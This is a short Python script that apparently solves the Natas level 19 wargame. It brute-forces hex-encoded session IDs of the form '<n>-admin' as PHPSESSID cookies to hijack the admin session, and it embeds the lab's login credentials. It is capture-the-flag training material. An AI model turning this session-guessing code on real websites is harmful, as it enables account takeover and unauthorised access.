# https://blogcompsci.wordpress.com/2014/11/12/natas-level-19-%E2%86%92-level-20/

import requests
from bs4 import BeautifulSoup
from time import time
from math import floor
import hashlib

import codecs
hex_encode = lambda s: codecs.getencoder('hex')(s.encode())[0].decode()

def fetch(cookie):
    response = requests.get(
        'http://natas19.natas.labs.overthewire.org/',
        auth=('natas19', 'tnwER7PdfWkxsG4FNWUtoAZ9VyZTJqJr'),
        # params={
            # 'username': name,
            # 'password': '',
            # 'debug': True,
        # },
        cookies = {
            'PHPSESSID': cookie,
        },
    )
    return response

# s = dict(fetch('admin').cookies)['PHPSESSID']
# print(bytes.fromhex(s).decode('utf-8'))
for i in range(640 + 1):
    t = hex_encode('{}-admin'.format(i))
    print(f'try with {t} = {bytes.fromhex(t).decode('utf-8')}')
    response = fetch(t)
    content = response.content.decode()
    if 'You are logged in as a regular user.' not in content:
        print(content)
        exit(0)
